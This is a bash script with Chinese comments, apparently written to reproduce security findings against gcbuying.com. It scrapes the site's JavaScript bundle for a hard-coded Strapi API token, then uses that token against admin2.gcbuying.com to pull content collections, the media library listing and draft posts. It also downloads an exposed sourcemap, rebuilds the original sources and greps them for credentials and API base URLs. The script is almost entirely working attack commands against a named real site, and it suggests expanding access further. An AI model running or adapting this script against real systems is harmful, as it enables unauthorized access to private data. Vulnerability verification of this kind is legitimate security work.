#!/usr/bin/env bash
# 目标：gcbuying.com 前端 bundle 内硬编码 Strapi API Token -> admin2 内容 API 非预期读取
# 来源：task#19 / finding_id=47（另见 finding_id=44 sourcemap 路径，同一枚 token；finding_id=60 为 app.gcbuying.com 侧 sourcemap 独立取证，本篇 §7）
# 判据：无头 403 vs 带头 200；upload/files 返回 1000+ 条；draft total > published total
set -u
FRONT="${1:-gcbuying.com}"          # 用户端 SPA 宿主（app.gcbuying.com 同样命中）
STRAPI="${2:-admin2.gcbuying.com}"  # Strapi 后台 API 宿主
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36'
CURL="curl -sk --noproxy '*' -A $UA"   # 有系统代理必须 --noproxy '*'，否则结论不可信

echo "[0] 从首页取当前 bundle 名（不要写死 hash）"
$CURL "https://$FRONT/" -o idx.html
BUNDLE=$(grep -oE '/assets/[A-Za-z0-9._-]+\.js' idx.html | sort -u | head -1)
echo "    bundle = ${BUNDLE:-<未找到>}"

echo "[1] 下载 bundle 并抠 baseUrl / Bearer token（压缩后仍是明文，无需 sourcemap）"
$CURL "https://$FRONT$BUNDLE" -o app_bundle.js -w '    HTTP %{http_code}  size=%{size_download}\n'
echo "    -- baseUrl:"
grep -oE 'baseUrl:"[^"]+"' app_bundle.js | sort -u | head -5
echo "    -- authorization 头:"
grep -oE '[Aa]uthorization"[^,}]{0,20}Bearer [A-Za-z0-9._-]{20,}' app_bundle.js | head -3 | sed -E 's/(Bearer [A-Za-z0-9]{8})[A-Za-z0-9._-]+/\1<REDACTED>/'
TOK=$(grep -oE 'Bearer [A-Za-z0-9._-]{20,}' app_bundle.js | head -1 | awk '{print $2}')
if [ -z "${TOK:-}" ]; then
  echo "    [-] 没抠到 token，补跑：grep -oE '(apiToken|token:)[\"'\'']?[A-Za-z0-9._-]{20,}' app_bundle.js"
  exit 2
fi
echo "    token 长度 = ${#TOK}"

echo "[2] 基线对照：不带 Token 必须被拒（否则说明这条不是漏洞）"
$CURL -o /dev/null -w '    no-auth  /api/announcements -> HTTP %{http_code}\n' \
  "https://$STRAPI/api/announcements"

echo "[3] 带 Token 读内容集合（200 + documentId/attributes 结构 = 有效）"
for ep in announcements blogs banners testimonials faqs about-us how-to-trade; do
  code=$($CURL -o "resp_$ep.json" -w '%{http_code}' \
    -H "Authorization: Bearer $TOK" \
    "https://$STRAPI/api/$ep?pagination[pageSize]=100")
  echo "    /api/$ep -> $code  bytes=$(wc -c < "resp_$ep.json")"
done

echo "[4] upload 插件：全量媒体库清单（这一项决定影响面）"
$CURL -H "Authorization: Bearer $TOK" -o upload_files.json -w '    HTTP %{http_code}  size=%{size_download}\n' \
  "https://$STRAPI/api/upload/files?pagination[pageSize]=2000"
# 条数与资产域名分布（S3 桶 vs 本地 /uploads/）
grep -o '"id":[0-9]*' upload_files.json | wc -l
grep -oE 'https?://[^"/]+' upload_files.json | sort | uniq -c | sort -rn | head -5

echo "[5] 草稿内容判据：draft 的 total 必须大于已发布 total"
for q in "?status=draft&pagination[pageSize]=1" "?pagination[pageSize]=1"; do
  echo -n "    /api/blogs$q -> "
  $CURL -H "Authorization: Bearer $TOK" "https://$STRAPI/api/blogs$q" \
    | grep -oE '"total":[0-9]+' | head -1
done

echo "[6] 后续：内容面拿到的是图文/公告/FAQ 与媒体清单；找上传者与原始素材从这里扩"
echo "    多语言/多站：把 Accept-Language、?locale=xx 打一遍；深分页用 pagination[page]=N 逐页翻"

########################################################################
# §7 sourcemap 全文取证（finding_id=60，app.gcbuying.com 侧独立实测）
# 结论：生产 bundle 尾部保留 //# sourceMappingURL=index.<hash>.js.map，
#       且 .js.map 无任何访问控制，匿名整包下载 32,663,865 字节。
########################################################################
# 7.1 尾部指令
#   GET /assets/index.fa177e4d.js HTTP/2
#   Host: app.gcbuying.com
#   -> 200, content-type: application/javascript, content-length: 2194292
#      末尾: //# sourceMappingURL=index.fa177e4d.js.map
#
# 7.2 匿名整包下载
#   GET /assets/index.fa177e4d.js.map HTTP/2
#   Host: app.gcbuying.com
#   -> 200, content-type: application/json; charset=utf-8
#      content-disposition: inline; filename="index.fa177e4d.js.map"
#      content-length: 32663865
curl -sk --noproxy '*' -D - -o app.js.map \
  "https://app.gcbuying.com/assets/index.fa177e4d.js.map"
# 7.3 解析判据：1372 个源文件全部带 sourcesContent，合计 28,651,083 字符
python3 -c "import json;d=json.load(open('app.js.map'));print(len(d['sources']),len(d['sourcesContent']),sum(len(x or '') for x in d['sourcesContent']))"
# 7.4 还原 198 个 src/ 业务文件后直接命中凭据（值已脱敏）
python3 - <<'EOF'
import json,os
d=json.load(open('app.js.map'))
for s,c in zip(d['sources'],d['sourcesContent']):
    if c is None: continue
    p=os.path.join('src',s.lstrip('/').replace('..','_'))
    os.makedirs(os.path.dirname(p),exist_ok=True)
    open(p,'w').write(c)
EOF
grep -rn "Bearer" src/ | head          # src/src/app/api/strapiApiSlice.ts:9 命中 Strapi Content API Bearer Token
grep -rnoE 'https://[a-z0-9.-]+\.gcbuying\.com' src/ | sort -u | wc -l   # 19 个 API 基址
# 7.5 阴性对照：后台站 .map 不存在（回 index.html 壳），证明是用户端单点疏漏
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' \
  "https://admin.gcbuying.com/assets/index-82e498e4.js.map"
#   -> 200 1067 text/html; charset=utf-8   （size 极小 + text/html = 壳，不是 map）